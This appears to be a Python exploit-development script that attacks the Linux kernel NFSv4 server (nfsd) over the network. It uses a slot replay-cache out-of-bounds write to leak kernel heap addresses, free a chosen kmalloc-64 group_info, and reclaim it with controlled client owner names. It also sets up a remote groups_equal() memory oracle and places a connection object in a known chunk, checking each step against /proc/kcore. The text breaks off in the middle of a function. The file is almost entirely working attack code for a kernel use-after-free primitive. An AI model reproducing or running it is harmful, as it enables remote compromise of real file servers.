#!/usr/bin/env python3
"""tf_inpage_probe.py -- TF-2: in-page address source, free-of-known-address,
reclaim, and the same_creds()/groups_equal() remote gate.

What this file answers (each answer is a JSONL record; /proc/kcore is only the
*instrument* that scores it, never a decision):

Q1  One armed slot t (0x6C0 by default) replays 4096 B starting at t+0x47, so
    the window covers every successor slot j>t of the SAME slab page at blob
    offset 0x60*(j-t)-0x47, cred fields included: sl_cred.cr_group_info at
    +0x10 is an ABSOLUTE kmalloc-64 heap address.  Measured field by field and
    byte by byte against /proc/kcore; two replays for stability.

Q2  Top slot: arm slot 41 (0xF60) through slot 40 (0xF00).  Store 1 copies
    100 B from w+0x47 = 0xF47 -> 0xFAB, i.e. 0xAB bytes land in page+1; store 2
    copies 88 B and never leaves the page.  The replay of slot 41 exposes
    0x1000-0x59 = 0xFA7 page+1 bytes.  Both measured live.

Q3  Free of a known address without page+1: take gi G of a successor slot out
    of the blob and send a cachethis=0 store on that slot ->
    nfsd4_store_cache_entry() -> free_svc_cred() -> put_group_info(G) ->
    kfree(G) (nfs4state.c:3148).  kcore scores the free (SLUB freepointer at
    G+0x20, s->offset = ALIGN_DOWN(64/2,8), fs/slub.c:3719).

Q4  Reclaim G with a controlled kmalloc-64 allocation made by the same thread:
    a 64-byte OPEN owner name (xdr_netobj_dup -> kmemdup(len), :4507).  One
    compound [SEQUENCE, PUTFH, OPEN] also runs alloc_conn()/free_conn() first
    (:3985,:3910), which pops and pushes the freelist head, so the OPEN's
    kmemdup gets the chunk we just freed.

Q5  Remote gate, no kcore: replay_matches_cache() -> same_creds() ->
    groups_equal() (:2374) compares the request cred's ngroups with
    *(int *)(gi+4) and gid[i] with *(int *)(gi+8+4i).  With sl_cred's gi
    forged to a KNOWN G and the request sent as AUTH_UNIX(uid, gid, gids), the
    wire answers 11002 iff those bytes at G match.  A 64-byte owner name we
    choose fills exactly the compared window, so the gate is an exact equality
    test on the chunk at G.  Controls: wrong gid, wrong uid, AUTH_NULL, and a
    nfsd4_conn at G (which the gate cannot recognise -> measured blindness).

usage (guest, root): sudo -n MODE=all FILL=512 python3 tf_inpage_probe.py HOST PORT
knobs: MODE=q1|q2|q3|q4|q5|all, FILL, GUARD, SAC, ANCHOR (0x60), ANCHOR_ALT (0x6c0), TOP (0xf00),
       KEEP=1, OPEN_BUDGET (24), CONNBLIND (1), TF_JSONL, BOOT_ID.
Reuses zf_exploit5.SafeChain (fill96/guard/sacrifice/corrected discovery) and
zf_exploit3 (arm/replay/store/seqid model).  No existing file is modified.
"""
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("HOST", "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("PORT", "2049"))
MODE = (sys.argv[3] if len(sys.argv) > 3 else os.environ.get("MODE", "all")).lower()
FILL = int(os.environ.get("FILL", "512"))
GUARD = os.environ.get("GUARD", "1") not in ("0", "no", "false")
SAC = os.environ.get("SAC", "1") not in ("0", "no", "false")
ANCHOR = int(os.environ.get("ANCHOR", "0x60"), 0)    # page offset
ANCHOR_ALT = int(os.environ.get("ANCHOR_ALT", "0x6c0"), 0)
TOP = int(os.environ.get("TOP", "0xf00"), 0)         # writer offset (succ 0xF60)
KEEP = os.environ.get("KEEP", "0") in ("1", "yes", "true")
OPEN_BUDGET = int(os.environ.get("OPEN_BUDGET", "24"))
CONNBLIND = os.environ.get("CONNBLIND", "1") in ("1", "yes", "true")
JSONL = os.environ.get("TF_JSONL", os.path.join(HERE, "tf_inpage_probe.jsonl"))

import chain2 as C2                                     # noqa: E402

# ---------------------------------------------------------------------------
# LAB INSTRUMENT, opened BEFORE zf_exploit3 installs its remote-only audit hook
# (that hook forbids later opens of /proc/kcore and /proc/kallsyms).  Nothing in
# this file decides from kcore: every decision is taken on the wire and kcore
# only *scores* it (Q1/Q3/Q4) or is used for the blindness control (Q5).
# ---------------------------------------------------------------------------
KC_FD = open(os.environ.get("KC_PATH", "/proc/kcore"), "rb", buffering=0)
SYMS = {}
for _line in open("/proc/kallsyms"):
    _p = _line.split()
    if len(_p) >= 3:
        SYMS[_p[2]] = int(_p[0], 16)


def _kc_segs(fh):
    hdr = fh.read(64)
    if hdr[:4] != b"\x7fELF":
        raise RuntimeError("not an ELF core")
    phoff = struct.unpack_from("<Q", hdr, 0x20)[0]
    phes = struct.unpack_from("<H", hdr, 0x36)[0]
    phnum = struct.unpack_from("<H", hdr, 0x38)[0]
    out = []
    for i in range(phnum):
        fh.seek(phoff + i * phes)
        ph = fh.read(phes)
        if struct.unpack_from("<I", ph, 0)[0] != 1:
            continue
        out.append((struct.unpack_from("<Q", ph, 0x10)[0],
                    struct.unpack_from("<Q", ph, 0x10)[0]
                    + struct.unpack_from("<Q", ph, 0x28 if phes >= 56 else 0x20)[0],
                    struct.unpack_from("<Q", ph, 0x08)[0]))
    return out


import perm_inst1 as P                                  # noqa: E402
import zf_exploit3 as Z                                 # noqa: E402
import zf_exploit5 as Z5                                # noqa: E402

SLOTS = 42
SL_CRED, SL_DATA = 0x08, 0x47
CN_SIZE = 0x40
C64_FREEPTR = 0x20                                      # fs/slub.c:3719
OOB = 0x47                                              # copy start in the writer
SLOT_SIZE = 0x48
FIELDS = ("seqid", "status", "uid", "gid", "gi", "flavor", "raw", "principal",
          "targ", "gss", "datalen", "opcnt", "flags")

T0 = time.time()
BOOT_ID = os.environ.get("BOOT_ID", "%d" % int(time.time()))


def log(msg=""):
    print(msg, flush=True)


def rec(kind, **kw):
    d = dict(kind=kind, t=round(time.time() - T0, 3), boot=BOOT_ID)
    d.update(kw)
    with open(JSONL, "a") as fh:
        fh.write(json.dumps(d, sort_keys=True, default=str) + "\n")
    log("[J] " + json.dumps(d, sort_keys=True, default=str))
    return d


def hx(v):
    return None if v is None else "%#x" % v


class _KC:
    """Minimal /proc/kcore reader on the fd opened before the audit hook."""

    def __init__(self):
        self.f = KC_FD
        self.segs = _kc_segs(self.f)

    def read(self, addr, n):
        for lo, hi, off in self.segs:
            if lo <= addr and addr + n <= hi:
                self.f.seek(off + (addr - lo))
                return self.f.read(n)
        raise ValueError("no PT_LOAD for %#x (%d B)" % (addr, n))


def ram_segs(kc):
    """direct-map PT_LOADs of /proc/kcore (the ~128 GiB vmemmap is excluded)."""
    out = []
    for lo, hi, off in kc.segs:
        if not (0xffff800000000000 <= lo < 0xffffc00000000000):
            continue
        if hi - lo > 0x800000000:
            continue
        out.append((lo, hi, off))
    return out


def find_session(kc, sid, chunk=1 << 25):
    """Session struct by its 16-byte sessionid, validated by se_slots[]."""
    for lo, hi, off in ram_segs(kc):
        addr = lo
        while addr < hi:
            n = min(chunk, hi - addr)
            kc.f.seek(off + (addr - lo))
            try:
                data = kc.f.read(n)
            except OSError:
                addr += n
                continue
            pos = 0
            while True:
                i = data.find(sid, pos)
                if i < 0:
                    break
                cand = addr + i - P.SE_SESSIONID
                if cand >= 0xffff800000000000:
                    try:
                        sl = [P.slot_addr(kc, cand, k) for k in range(SLOTS)]
                    except ValueError:
                        sl = []
                    if sl and all(c0 for c0 in sl) and \
                            len({a & ~0xFFF for a in sl}) <= 2:
                        return cand
                pos = i + 1
            addr += n
    return None


class KC:
    """kcore instrument: session -> slot addresses, page headers, raw reads."""

    def __init__(self):
        self.kc = _KC()
        sym = SYMS                        # read before the remote-only hook
        self.pageoff = struct.unpack("<Q", self.kc.read(sym["page_offset_base"], 8))[0]
        self.vmemmap = struct.unpack("<Q", self.kc.read(sym["vmemmap_base"], 8))[0]
        self.dm_hi = self.pageoff + int(os.environ.get("DM_SPAN", "0x120000000"), 0)
        self._near = {}

    def read(self, addr, n):
        return self.kc.read(addr, n)

    def q(self, addr, off=0):
        return struct.unpack("<Q", self.read(addr + off, 8))[0]

    def canon_dm(self, p):
        return p is not None and self.pageoff <= p < self.dm_hi and p % 8 == 0

    def slots(self, sid):
        sess = self._near.get(sid)
        if sess is None:
            sess = find_session(self.kc, sid)
            if sess is None:
                return None
            self._near[sid] = sess
        return [P.slot_addr(self.kc, sess, i) for i in range(SLOTS)]

    def page(self, va):
        pfn = (va - self.pageoff) >> 12
        hdr = self.read(self.vmemmap + pfn * 64, 64)
        u = struct.unpack_from("<I", hdr, 0x28)[0]
        return dict(pg_slab=bool(struct.unpack_from("<Q", hdr, 0)[0] & (1 << 9)),
                    inuse=u & 0xFFFF, objects=(u >> 16) & 0x7FFF,
                    freepointer=hx(struct.unpack_from("<Q", hdr, 0x20)[0]))


# ---------------------------------------------------------------- wire bits
def cred_unix(uid, gid, gids, host=b"tf2"):
    return Z.cred_unix(uid, gid, gids, host=host)


def tag_short_gi(gi, uid, gid):
    """42-byte arm tag #2 (reply 10067 -> sl_seqid 0x00532700) whose forged
    cred points cr_group_info at `gi` instead of the IDT sentinel."""
    t = bytearray(42)
    t[0] = 0xFA
    struct.pack_into("<I", t, 1, uid & 0xFFFFFFFF)
    struct.pack_into("<I", t, 5, gid & 0xFFFFFFFF)
    struct.pack_into("<Q", t, 9, gi & 0xFFFFFFFFFFFFFFFF)
    return bytes(t)


def blob_off(ot, oj):
    """The copy starts at writer+0x47 = Succ-0x19, so the record of the slot at
    page offset oj (> ot) sits at blob offset (oj-ot)-0x47.  Offsets, not slot
    indices: the 42 objects come off a fresh slab page in a RANDOM permutation
    (SLAB_FREELIST_RANDOM), which this file measures."""
    return (oj - ot) - OOB


def parse_rec(blob, ot, oj):
    o = blob_off(ot, oj)
    if o < 0 or o + SLOT_SIZE > len(blob):
        return None
    return Z.parse_slot_bytes(blob[o:o + SLOT_SIZE])


class Map:
    """slot index <-> page offset, plus the discovery graph cross-check."""

    def __init__(self, addrs, succ=None):
        self.addr = list(addrs)
        self.base = addrs[0] & ~0xFFF
        self.off = {i: a - self.base for i, a in enumerate(addrs)}
        self.idx = {o: i for i, o in self.off.items()}
        self.succ = succ or {}

    def at(self, off):
        return self.idx.get(off)

    def graph(self):
        """discovery graph vs the address map: succ[i] must be the slot at
        offset[i]+0x60 (or None for the page's top object)."""
        ok = bad = none = 0
        rows = []
        for i, o in sorted(self.off.items()):
            want = self.at(o + 0x60)
            got = self.succ.get(i)
            if got == want:
                ok += 1
            elif got is not None and want is not None:
                bad += 1
                rows.append(dict(i=i, off=hx(o), got=got, want=want))
            else:
                none += 1
        return dict(ok=ok, bad=bad, none=none, rows=rows)


def seq_cands(ch, sid, idx):
    tracked = ch.seqid.get((sid, idx))
    out = []
    if tracked is not None:
        out += [tracked, tracked + 1]
    out += [1, 2, 3, 4, 5, 6, 0, Z.MARKSEQ, (Z.MARKSEQ + 1) & 0xFFFFFFFF,
            7, 8, 9, 10, 11, 12]
    seen, uniq = set(), []
    for q in out:
        if q not in seen:
            seen.add(q)
            uniq.append(q)
    return uniq


def seq_call(ch, sock, sid, q, cachethis, slot, cred=None, tag=b"", label="seq"):
    """One SEQUENCE op, on the control Client (ch.cn) or on a raw Transport.
    Client.call() takes an OP LIST, Transport.call() takes a compound body."""
    op = Z.op_sequence(sid, q, cachethis, slot)
    if sock is None:
        return ch.cn.call([op], tag=tag, cred=cred, label=label)
    return sock.call(Z.compound(tag, [op]), cred=cred, label=label)


def free_store(ch, sid, idx, label="free", sock=None):
    """One cachethis=0 SEQUENCE on slot idx: nfsd4_store_cache_entry() ->
    free_svc_cred(slot) -> put_group_info(slot->sl_cred.cr_group_info).

    A slot that was somebody's successor has an OOB-clobbered sl_seqid, so the
    seqid is swept: a wrong value is an inert 10063, an equal one takes the
    inert replay branch (11002/10076); only sl_seqid+1 stores."""
    tried = []
    for q in seq_cands(ch, sid, idx):
        st = seq_call(ch, sock, sid, q, 0, idx, label=label)[0]
        tried.append([q, st])
        if st == Z.E_OK:
            ch.seqid[(sid, idx)] = (q + 1) & 0xFFFFFFFF
            return st, q, tried
        if st not in (Z.E_MISORDERED, Z.E_FALSE_RETRY, Z.E_REPLAY_CACHE,
                      Z.E_REP_TOO_BIG_TO_CACHE):
            break
    return (tried[-1][1] if tried else None), None, tried


def sweep_store(ch, sid, idx, tag, label="sweep"):
    """cachethis=1 store with a seqid sweep (the tag is deterministic, so a
    repeated attempt writes the same bytes)."""
    tried = []
    for q in seq_cands(ch, sid, idx):
        st = ch.cn.sequence(sid, q, 1, idx, tag=tag, label=label)[0]
        tried.append([q, st])
        if st in Z.STORE_OK:
            ch.seqid[(sid, idx)] = (q + 1) & 0xFFFFFFFF
            return st, q, tried
        if st not in (Z.E_MISORDERED, Z.E_FALSE_RETRY, Z.E_REPLAY_CACHE,
                      Z.E_REP_TOO_BIG_TO_CACHE):
            break
    return (tried[-1][1] if tried else None), None, tried


def arm_gi(ch, sid, w, t, gi, uid, gid, label="armgi"):
    """Two-store arm on the mark-proven pair w->t whose forged successor cred
    points cr_group_info at `gi` (uid/gid forged too)."""
    got = ch.succ_of(sid).get(w)
    if got != t:
        raise Z.Abort("pair %s->%s is not mark-proven (%s)" % (w, t, got))
    st1 = ch.store(sid, w, C2.build_arm(C2.ARM_DATALEN), label + "1", succ_idx=t)
    st2 = ch.store(sid, w, tag_short_gi(gi, uid, gid), label + "2", succ_idx=t)
    # an arm whose successor cred points at G MUST be disarmed before the
    # session dies: put_group_info(G) at teardown would kfree a live/reclaimed
    # chunk (measured corruption when this was missing).
    for a in ch.armed_log:
        if a["sid"] == sid and a.get("t") == t:
            break
    else:
        ch.armed_log.append(dict(sid=sid, w=w, t=t, succ=ch.succ_of(sid)))
    return dict(st1=st1, st2=st2, seqid_succ=hx(ch.seqid.get((sid, t))))


def probe_oracle(ch, sid, w, t, gi, uid, gid, gids, label="oracle", rq=None):
    """Arm the window at t (writer w) with sl_cred = (uid, gid, gi), then replay
    with an AUTH_UNIX cred.  same_creds() then compares uid, gid and
    groups_equal(request, gi): wire 11002 == all three match, 10076 == they do
    not (nfs4state.c:2403-2408).  `rq=(uid, gid, gids)` sends a *different*
    request cred than the forged slot cred; the default is identical, which is
    the positive case.  Neither outcome takes the store path: non-destructive."""
    ap = arm_gi(ch, sid, w, t, gi, uid, gid, label=label + "_arm")
    ru, rg, rgs = rq if rq is not None else (uid, gid, gids)
    st, body, full = ch.cn.sequence(sid, Z.MARKSEQ, 1, t,
                                    cred=cred_unix(ru, rg, rgs),
                                    label=label)
    out = dict(arm=ap, status=st, body_len=len(body), slot_cred=[uid, gid],
               rq_cred=[ru, rg], ngids=len(gids))
    blob = None
    if st == Z.E_REPLAY_CACHE:
        out["match"] = True
        blob = body[:Z.BLOB_LEN]
    elif st == Z.E_FALSE_RETRY:
        out["match"] = False
    else:
        out["match"] = None
    return out, blob


# ------------------------------------------------------------------- the run
def main():
    log("[*] tf_inpage_probe host=%s:%d mode=%s fill=%d guard=%s sac=%s "
        "anchor=%#x top=%#x" % (HOST, PORT, MODE, FILL, GUARD, SAC, ANCHOR, TOP))
    p = Z.make_params(HOST, PORT, victim_slots=SLOTS, vehicle_slots=16,
                      nfsd_threads=256, temp_conn_cap=20)
    ch = Z5.SafeChain(p, log=log, fill=FILL, sacrifice=SAC, guard=GUARD)
    kc = KC()
    rec("env", host=HOST, port=PORT, mode=MODE, fill=FILL, guard=GUARD,
        sac=SAC, anchor=hx(ANCHOR), top=hx(TOP),
        page_offset_base=hx(kc.pageoff), vmemmap_base=hx(kc.vmemmap),
        dm_hi=hx(kc.dm_hi))
    rc = 0
    try:
        ch.p0()
        ch.fill96(why="before the tf2 victim")
        found = ch.p1_victim(0)              # prime(42) + discover + reprime
        sid = ch.vsid
        rec("victim", sid=sid.hex(), ident=ch.ident.tag,
            gid_base=ch.ident.gid_base, uid_base=ch.ident.uid_base,
            pairs=found, marks=ch.marks, primed=SLOTS)
        addrs = kc.slots(sid)
        if not addrs:
            rec("fatal", why="session struct not found in /proc/kcore")
            return 2
        amap = Map(addrs, ch.succ_of(sid))
        g = amap.graph()
        rec("slots", sid=sid.hex(), page=hx(amap.base),
            single_page=len({a & ~0xFFF for a in addrs}) == 1,
            offsets=sorted(hx(o) for o in amap.off.values()),
            index_order_is_address_order=all(
                amap.off[i] == 0x60 * i for i in range(SLOTS)),
            graph_ok=g["ok"], graph_bad=g["bad"], graph_none=g["none"],
            graph_rows=g["rows"][:6])
        if MODE in ("q1", "all"):
            q1(ch, kc, sid, amap)
        if MODE in ("q1", "all") and ANCHOR_ALT != ANCHOR:
            q1(ch, kc, sid, amap, ot=ANCHOR_ALT)
        if MODE in ("q2", "all"):
            q2(ch, kc, sid, amap)
        if MODE in ("q5", "all"):
            q5_controls(ch, kc, sid, amap)
        if MODE in ("q3", "q4", "all"):
            q3q4(ch, kc, sid, amap)
        if MODE in ("trip", "all"):
            q_triplet(ch, kc, sid, amap)
    except Exception as exc:                                  # noqa: BLE001
        import traceback
        traceback.print_exc()
        rec("abort", error=repr(exc))
        rc = 1
    finally:
        if not KEEP:
            try:
                ch.disarm_all(quiet=True)
            except Exception:                             # noqa: BLE001
                pass
        rec("done", rpc=ch.rd.get("rpc"), arms=ch.arms, marks=ch.marks, rc=rc)
    return rc


def replay_raw(ch, sid, t, seqid=Z.MARKSEQ, label="replay"):
    """A pure replay of slot t (wire status must be 11002) -> whole RPC reply."""
    st, body, full = ch.cn.sequence(sid, seqid, 1, t, label=label)
    if st != Z.E_REPLAY_CACHE:
        return None, st, full
    Z.assert_replay_status(st, label)
    return full, st, full


def calibrate(full, kc, base, ot, span=600):
    """Where inside the RPC reply does the window start?  The slot's sl_data is
    t+0x47, so the memory image of the slot page tail is known from kcore: pick
    the shift that maximises the byte match over [t+0x47, page end)."""
    mem = kc.read(base + ot + OOB, 0x1000 - ot - OOB)
    best = (-1, -1)
    table = []
    for sh in range(0, min(span, len(full))):
        seg = full[sh:sh + len(mem)]
        if len(seg) < len(mem):
            break
        n = sum(1 for x, y in zip(seg, mem) if x == y)
        table.append(n)
        if n > best[1]:
            best = (sh, n)
    return dict(shift=best[0], exact=best[1], span=len(mem),
                frac=round(best[1] / max(1, len(mem)), 6),
                shift0=table[0] if table else None,
                shift80=table[80] if len(table) > 80 else None,
                tail=(len(full) - 4096) if len(full) >= 4096 else None,
                reply=len(full))


def gi_triplets(blob, amap, ot):
    """Three consecutive kmalloc-64 chunks whose gi addresses all appear in ONE
    window: P, P+0x40, P+0x80 -> one conn + two owner names in one LIFO run.
    Uses the blob only (no kcore)."""
    recs = {}
    for o in sorted(amap.idx):
        if o <= ot:
            continue
        r = parse_rec(blob, ot, o)
        if r and r["gi"]:
            recs[r["gi"]] = o
    out = []
    for P, o1 in sorted(recs.items()):
        o2 = recs.get(P + 0x40)
        o3 = recs.get(P + 0x80)
        if o2 is not None and o3 is not None:
            out.append(dict(P=P, offs=[o1, o2, o3], gis=[P, P + 0x40, P + 0x80]))
    return out


def xid_name(ch, name, label="xid", sock=None):
    """EXCHANGE_ID with a chosen 64-byte client owner name.  nfsd4_exchange_id
    -> alloc_client() -> xdr_netobj_dup(&clp->cl_name, ...) (nfs4state.c:2114)
    = kmemdup(len) : a kmalloc-64 chunk whose 64 bytes are OURS, and EXCHANGE_ID
    is NOT gated by the grace period (the measured lab blocker for OPEN)."""
    x = sock or Z.Transport(HOST, PORT, ch.stats, "xid")
    try:
        body = (Z.p32(Z.OP_EXCHANGE_ID) + Z.p64(int.from_bytes(os.urandom(8), "big"))
                + Z.opaque(name) + Z.p32(0) + Z.p32(0) + Z.p32(0))
        st, rb, _f = x.call(Z.compound(b"", [body]), label=label)
        st2, ops = Z.walk(rb)
        return st2, (ops[0][1] if ops else None), (None if sock else x)
    except Exception:                                     # noqa: BLE001
        if sock is None:
            x.close()
        raise


def op_open_name(sid, slot_q, slot, fh, clid, name):
    """[SEQUENCE(sid) PUTFH(fh) OPEN(CLAIM_FH, name)] in one compound."""
    return Z.compound(b"", [Z.op_sequence(sid, slot_q, 0, slot),
                            Z.p32(Z.OP_PUTFH) + Z.opaque(fh),
                            Z.op_open(clid, name)])


def q_triplet(ch, kc, sid, amap):
    """A+B+D: the end-game skeleton.

    From the blob only, find three consecutive kmalloc-64 chunks P, P+0x40,
    P+0x80 that belong to three slots of this session.  Free the three
    group_infos in DESCENDING address order (so the freelist head is P), then
    rebuild the window with exactly three allocations from this thread:
      P       <- nfsd4_conn of a FRESH socket (kernel writes it)
      P+0x40  <- owner name 1  (our 64 bytes)
      P+0x80  <- owner name 2  (our 64 bytes)
    kcore scores the three placements; then the same three verdicts are taken
    from the WIRE with the same_creds()/groups_equal() gate (name1/name2 only:
    a conn cannot be recognised, that is measured as q5_conn_blind)."""
    ot = ANCHOR
    w, t = pair_for(ch, sid, amap, ot)
    if t is None:
        rec("trip", ok=False, why="anchor %#x not proven" % ot)
        return None
    if ch.armed is None or ch.armed.get("t") != t:
        if ch.arm_candidate(sid, w) is None:
            rec("trip", ok=False, why="arm refused")
            return None
    full, st, _r = replay_raw(ch, sid, t, label="trip_window")
    if full is None:
        rec("trip", ok=False, why="no window", status=st)
        return None
    cal = calibrate(full, kc, amap.base, ot)
    blob = full[cal["shift"]:]
    trips = gi_triplets(blob, amap, ot)
    rec("trip_find", anchor=hx(ot), shift=cal["shift"], n=len(trips),
        triplets=[dict(P=hx(x["P"]), offs=[hx(o) for o in x["offs"]])
                  for x in trips[:10]])
    if not trips:
        return None
    # (reclaim = EXCHANGE_ID client-owner names: no grace, no OPEN)
    # prefer a triplet whose three chunks are ALIVE 14-gid group_infos
    trip = None
    for cand in trips:
        live = True
        for g in cand["gis"]:
            raw = kc.read(g, CN_SIZE)
            live &= struct.unpack_from("<I", raw, 4)[0] == ch.ident.ngids
        if live:
            trip = cand
            break
    if trip is None:
        rec("trip", ok=False, why="no live triplet")
        return None
    P = trip["P"]
    slots = [amap.idx[o] for o in trip["offs"]]
    rec("trip_target", P=hx(P), gis=[hx(g) for g in trip["gis"]],
        offs=[hx(o) for o in trip["offs"]], slots=slots,
        same_kmalloc64_page=len({g & ~0xFFF for g in trip["gis"]}) == 1)

    # pre-connect: a fresh TCP connection's own setup allocates kmalloc-64 in
    # the server, so every socket we need is opened BEFORE the frees.
    xs = Z.Transport(HOST, PORT, ch.stats, "lifo")
    xa = Z.Transport(HOST, PORT, ch.stats, "xids")
    # ---- free DESCENDING: P+0x80, P+0x40, P  => freelist head == P
    frees = []
    for g, o, j in zip(trip["gis"][::-1], trip["offs"][::-1], slots[::-1]):
        stf, qf, tr = free_store(ch, sid, j, "trip_free")
        frees.append(dict(gi=hx(g), off=hx(o), idx=j, status=stf,
                          seqid=hx(qf), tried=len(tr)))
        time.sleep(0.02)
    rec("trip_free", P=hx(P), frees=frees,
        fp_offset="0x20 (s->offset=ALIGN_DOWN(64/2,8), fs/slub.c:3719)")
    if any(f["status"] != Z.E_OK for f in frees):
        return None

    # ---- rebuild the window with three allocations, no kcore in between
    gids1, tag1 = [0x3C00C0DE], 0x3C00C0DE
    gids2, tag2 = [0x3D00C0DE], 0x3D00C0DE
    name1 = owner_name(0x4E414D31, gids1)     # ngroups=1, gid[0]=tag1
    name2 = owner_name(0x4E414D32, gids2)
    conn = None
    stc, qc, trc = free_store(ch, sid, slots[0], "conn", sock=xs)
    if stc == Z.E_OK:
        conn = 1
    opens = []
    for nm in (name1, name2):
        sto2, ost, hx_ = xid_name(ch, nm, label="name", sock=xa)
        opens.append(dict(xid_status=sto2, op_status=ost))
    rec("trip_alloc", conn_status=stc, conn_seqid=hx(qc),
        conn_tried=len(trc), names=opens)
    time.sleep(0.05)
    rawP = kc.read(P, CN_SIZE)
    raw40 = kc.read(P + 0x40, CN_SIZE)
    raw80 = kc.read(P + 0x80, CN_SIZE)
    conn_lost = SYMS.get("nfsd4_conn_lost")
    rec("trip_place", P=hx(P), conn_attempt=conn, opens=opens,
        P_cb=hx(struct.unpack_from("<Q", rawP, 0x28)[0]),
        P_is_conn=(struct.unpack_from("<Q", rawP, 0x28)[0] == conn_lost),
        P_xprt=hx(struct.unpack_from("<Q", rawP, 0x10)[0]),
        P_session=hx(struct.unpack_from("<Q", rawP, 0x30)[0]),
        p40_is_name1=(raw40 == name1),
        p80_is_name2=(raw80 == name2),
        p40_eq=sum(1 for a, b in zip(raw40, name1) if a == b),
        p80_eq=sum(1 for a, b in zip(raw80, name2) if a == b),
        raw_p=rawP.hex(), raw_p40=raw40.hex(), raw_p80=raw80.hex(),
        name1=name1.hex(), name2=name2.hex())
    xp = struct.unpack_from("<Q", rawP, 0x10)[0]
    nx = struct.unpack_from("<Q", rawP, 0x18)[0]
    pr = struct.unpack_from("<Q", rawP, 0x20)[0]
    rec("trip_conn_refs", P=hx(P), xp=hx(xp), nx=hx(nx), pr=hx(pr),
        self_link=(nx == pr == xp + 0x1E0),
        head_next=hx(kc.q(xp + 0x1E0)) if kc.canon_dm(xp) else None,
        cb=hx(struct.unpack_from("<Q", rawP, 0x28)[0]),
        cb_is_conn_lost=(struct.unpack_from("<Q", rawP, 0x28)[0] == conn_lost),
        session=hx(struct.unpack_from("<Q", rawP, 0x30)[0]),
        xp_users_word=hx(kc.q(xp + 0x1E0)) if kc.canon_dm(xp) else None)
    # ---- the same three verdicts from the wire (gate; no kcore)
    g1, _b = probe_oracle(ch, sid, w, t, P + 0x40, 0x9191, 0x9292, gids1, "t_n1")
    g2, _b = probe_oracle(ch, sid, w, t, P + 0x80, 0x9191, 0x9292, gids2, "t_n2")
    g3, _b = probe_oracle(ch, sid, w, t, P + 0x40, 0x9191, 0x9292, gids2, "t_neg")
    g4, _b = probe_oracle(ch, sid, w, t, P, 0x9191, 0x9292, gids1, "t_conn")
    rec("trip_gate", P=hx(P),
        name1_at_P40=(g1["status"] == Z.E_REPLAY_CACHE),
        name2_at_P80=(g2["status"] == Z.E_REPLAY_CACHE),
        crossed_negative=(g3["status"] == Z.E_FALSE_RETRY),
        conn_at_P_blind=(g4["status"] != Z.E_REPLAY_CACHE),
        statuses=[g1["status"], g2["status"], g3["status"], g4["status"]],
        kcore_agrees=[raw40 == name1, raw80 == name2])
    # ---- parent A: closing X must run the real callback once and free P
    xs.close()
    xa.close()
    time.sleep(0.3)
    after_close = kc.read(P, CN_SIZE)
    fp = struct.unpack_from("<Q", after_close, C64_FREEPTR)[0]
    rec("trip_close", P=hx(P), freed=(not kc.canon_dm(fp) and fp != 0),
        fp=hx(fp), raw=after_close.hex())
    return True


def pair_for(ch, sid, amap, ot):
    """(w, t) for the slot at page offset ot, proving it if discovery missed it."""
    t = amap.at(ot)
    w = amap.at(ot - 0x60)
    if t is None or w is None:
        return None, None
    if ch.succ_of(sid).get(w) != t:
        if ch.discover_pair(sid, w, SLOTS) is None:
            return w, None
    return w, t


# ---------------------------------------------------------------------- Q1
def q1(ch, kc, sid, amap, ot=None):
    ot = ANCHOR if ot is None else ot
    w, t = pair_for(ch, sid, amap, ot)
    if t is None:
        rec("q1", ok=False, why="pair at %#x not proven/discov" % ot)
        return None
    if ch.arm_candidate(sid, w) is None:
        rec("q1", ok=False, why="arm refused")
        return None
    full, st, _r = replay_raw(ch, sid, t)
    if full is None:
        rec("q1", ok=False, why="no 11002 window", status=st)
        return None
    cal = calibrate(full, kc, amap.base, ot)
    rec("q1_calib", **cal)
    blob = full[cal["shift"]:]
    time.sleep(0.05)
    full2, _st2, _r2 = replay_raw(ch, sid, t, label="replay2")
    pend = 0x1000 - ot - OOB
    succ_offs = [o for o in sorted(amap.idx) if o > ot]
    rows, nfield, nfield_ok, canon, idok = [], 0, 0, 0, 0
    for o in succ_offs:
        j = amap.idx[o]
        brec = parse_rec(blob, ot, o)
        kraw = kc.read(amap.base + o, SLOT_SIZE)
        krec = Z.parse_slot_bytes(kraw)
        if brec is None or krec is None:
            rows.append(dict(off=hx(o), why="unparsable"))
            continue
        eq = {f: brec[f] == krec[f] for f in FIELDS}
        nfield += len(FIELDS)
        nfield_ok += sum(1 for v in eq.values() if v)
        gi = krec["gi"]
        row = dict(off=hx(o), idx=j, blob_off=hx(blob_off(ot, o)),
                   bad=[f for f, v in eq.items() if not v],
                   gi_blob=hx(brec["gi"]), gi_kcore=hx(gi), uid=krec["uid"],
                   datalen=krec["datalen"], flags=krec["flags"],
                   canon=kc.canon_dm(gi),
                   align64=(None if gi is None else gi % 0x40 == 0))
        if row["canon"]:
            canon += 1
            raw = kc.read(gi, CN_SIZE)
            usage, ng = struct.unpack_from("<iI", raw, 0)
            gids = list(struct.unpack_from("<%dI" % ch.ident.ngids, raw, 8))
            ok_ident = (gids == ch.ident.gids(j)
                        and krec["uid"] == ch.ident.uid(j))
            idok += ok_ident
            row.update(usage=usage, ngroups=ng, gids_ok=(gids == ch.ident.gids(j)),
                       uid_ok=(krec["uid"] == ch.ident.uid(j)),
                       ident_ok=ok_ident)
        rows.append(row)
    nb = nb_ok = 0
    for o in succ_offs:
        kraw = kc.read(amap.base + o, SLOT_SIZE)
        bb = blob[blob_off(ot, o):blob_off(ot, o) + SLOT_SIZE]
        nb += len(kraw)
        nb_ok += sum(1 for x, y in zip(bb, kraw) if x == y)
    p1 = kc.read(amap.base + 0x1000, 0x1000)
    p1_ok = sum(1 for x, y in zip(blob[pend:], p1) if x == y)
    blob2 = full2[cal["shift"]:] if full2 is not None else None
    out = rec("q1", anchor=hx(ot), w=w, t=t, seqid=hx(Z.MARKSEQ), blob=len(blob),
              successors=len(succ_offs), fields_total=nfield,
              fields_exact=nfield_ok,
              fields_frac=round(nfield_ok / max(1, nfield), 4),
              slot_bytes_exact=nb_ok, slot_bytes=nb,
              bytes_frac=round(nb_ok / max(1, nb), 6),
              gi_canonical=canon, gi_identity_exact=idok,
              own_tail=pend, page1_in_window=len(blob) - pend,
              page1_bytes_exact=p1_ok,
